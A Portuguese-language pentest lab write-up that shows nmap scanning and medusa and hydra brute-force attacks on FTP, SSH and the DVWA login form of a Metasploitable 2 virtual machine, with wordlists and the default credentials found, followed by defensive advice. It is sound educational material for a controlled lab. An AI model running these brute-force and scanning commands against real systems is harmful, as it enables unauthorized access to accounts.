markdown
# Laboratório de Pentest: Simulação de Ataques em Ambiente Controlado

> **Aviso Legal:** Este projeto foi realizado exclusivamente para fins educacionais em um ambiente virtualizado e isolado. As técnicas aqui descritas não devem ser aplicadas em sistemas sem autorização prévia.

## Objetivo

Simular três ataques de força bruta em um ambiente controlado utilizando máquinas virtuais no **VirtualBox**, com o **Kali Linux** como máquina atacante e o **Metasploitable 2** como máquina alvo, explorando os seguintes serviços:

1. **FTP** (Porta 21)
2. **SSH** (Porta 22)
3. **DVWA** (Aplicação Web / HTTP POST)

---

## Ambiente e Ferramentas

* **Hypervisor:** Oracle VM VirtualBox
* **Atacante:** Kali Linux
* **Alvo:** Metasploitable 2
* **Ferramentas utilizadas:** `nmap`, `medusa` e `hydra`

---

## Preparação do Ambiente

### Passo 1: Descobrir o IP do Metasploitable 2
Na máquina alvo, verifique o endereço IP atribuído à interface de rede:

```bash
ip a
# ou
ifconfig

```

> **Nota:** Nos exemplos abaixo, o IP do alvo variou entre `192.168.56.101` e `192.168.56.102` conforme a rede do VirtualBox. Substitua pelo IP atual da sua máquina alvo.

### Passo 2: Enumeração de portas e serviços com Nmap

Identificar portas abertas, serviços em execução, versões e possíveis vulnerabilidades:

**Varredura completa de portas TCP:**

```bash
sudo nmap -p- -T4 192.168.56.101

```

* Examina todas as 65.535 portas TCP.
* Identifica quais portas estão abertas.
* Permite descobrir serviços que não aparecem em varreduras padrão.

**Detecção de versões, scripts padrão e sistema operacional:**

```bash
sudo nmap -sV -sC -O 192.168.56.101

```

* Versões dos serviços em execução.
* Informações adicionais via scripts padrão (`-sC`).
* Sistema operacional provável (`-O`).

**Verificação de vulnerabilidades conhecidas:**

```bash
sudo nmap --script vuln -p 21,22,23,25,80,139,445 192.168.56.101

```

### Passo 3: Criação das wordlists (usuários e senhas)

As duas listas abaixo serão utilizadas em todos os ataques deste experimento:

**Lista de usuários (`usuarios.txt`):**

```bash
echo -e "admin\nroot\nuser\ntest\nmsfadmin\nftp\nanonymous\nguest" > usuarios.txt

```

**Lista de senhas (`senhas.txt`):**

```bash
echo -e "admin\n123456\npassword\n12345678\nroot\ntest\nmsfadmin\nguest" > senhas.txt

```

---

## Ataque 1: Serviço FTP

### Passo 1: Enumeração do serviço FTP

```bash
sudo nmap -sV -p 21 192.168.56.101
sudo nmap --script vuln -p 21 192.168.56.101

```

### Passo 2: Ataque de força bruta com Medusa

```bash
medusa -M ftp -h 192.168.56.102 -U usuarios.txt -P senhas.txt -t 6

```

### Passo 3: Validação das credenciais

Conecte-se ao serviço FTP utilizando as credenciais encontradas:

```bash
ftp 192.168.56.102

```

* **Login:** `msfadmin`
* **Senha:** `msfadmin`
* **Resultado:** Ataque bem-sucedido. Para encerrar a sessão, utilize o comando `exit`.

---

## Ataque 2: Serviço SSH

### Passo 1: Enumeração do serviço SSH

```bash
nmap -sV -sC -p 22 192.168.56.102

```

**Interpretação do resultado:**

| Informação | Resultado |
| --- | --- |
| **IP do alvo** | `192.168.56.102` |
| **Porta**      | `22/tcp` |
| **Estado**     | `open` |
| **Serviço**    | SSH |
| **Software**   | OpenSSH |
| **Versão**     | `4.7p1` |
| **Protocolo**  | SSH 2.0 |
| **Sistema**    | Linux |

### Passo 2: Ataque de força bruta com Medusa

```bash
medusa -M ssh -h 192.168.56.102 -U usuarios.txt -P senhas.txt -t 6

```

### Passo 3: Verificação das credenciais e resolução de erro de negociação

Ao tentar conectar diretamente via SSH a partir do Kali Linux, ocorreu o seguinte erro:

```text
┌──(severo㉿kali)-[~]
└─$ ssh -p 22 msfadmin@192.168.56.102
Unable to negotiate with 192.168.56.102 port 22: no matching host key type found. Their offer: ssh-rsa,ssh-dss

```

* **Motivo do erro:** O Kali Linux utiliza configurações de segurança mais recentes, enquanto o servidor antigo (`192.168.56.102`) oferece apenas os algoritmos legados `ssh-rsa` e `ssh-dss`.
* **Solução:** Habilitar temporariamente o algoritmo `ssh-rsa` na conexão:

```bash
ssh -o HostKeyAlgorithms=+ssh-rsa -p 22 msfadmin@192.168.56.102

```
* **Senha:** `msfadmin`

* **Resultado:** Ataque realizado com sucesso. Para sair da sessão, utilize `exit`.

---

## Ataque 3: Formulário Web do DVWA

### Passo 1: Análise da requisição de login

1. Acesse a página de login do DVWA no navegador no seguinte endereço http://192.168.56.102/dvwa/login.php. Use o IP da maquina a ser atacada.
2. Pressione `F12` para abrir as ferramentas de desenvolvedor e acesse a aba **Network**.
3. Realize uma tentativa de login com credenciais inválidas e observe os parâmetros da requisição:
* **Método:** `POST`
* **Campos:** `username` e `password`
* **Botão:** `Login=Login`
* **Mensagem de erro:** `Login failed`



### Passo 2: Ataque de força bruta com Hydra

```bash
hydra -L usuarios.txt -P senhas.txt 192.168.56.102 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"

```

**Explicação dos parâmetros:**

| Parâmetro | Função |
| --- | --- |
| `hydra` | Executa a ferramenta Hydra. |
| `-L usuarios.txt` | Carrega a lista de nomes de usuários. |
| `-P senhas.txt` | Carrega a lista de senhas. |
| `192.168.56.102` | Endereço IP da máquina alvo. |
| `http-post-form` | Define o método de teste por formulário HTTP POST. |
| `/dvwa/login.php` | Caminho da página de login. |
| `username=` | Campo que recebe o nome do usuário. |
| `^USER^` | Marcador substituído pelo usuário da lista. |
| `password=` | Campo que recebe a senha. |
| `^PASS^` | Marcador substituído pela senha da lista. |
| `Login=Login` | Envia o valor do botão de login. |
| `F=Login failed` | Identifica a mensagem que indica falha na autenticação. |

### Passo 3: Testando as credenciais

Utilize as credenciais obtidas pelo Hydra diretamente no formulário web do DVWA.

* **Login:** `admin`
* **Senha:** `password`
* **Resultado:** Ataque bem-sucedido.

---

## Considerações Finais

Os três ataques demonstraram a facilidade com que credenciais fracas ou padrão (como `msfadmin:msfadmin`) podem ser comprometidas quando não há mecanismos de proteção ativos. Em ambientes reais, recomenda-se:

* Utilizar senhas fortes e únicas, evitando credenciais padrão.
* Implementar bloqueio de tentativas ou limitação de taxa (*rate limiting* / `fail2ban`).
* Manter serviços e algoritmos criptográficos atualizados (evitando protocolos legados como FTP em texto claro e algoritmos SSH obsoletos).

```

```
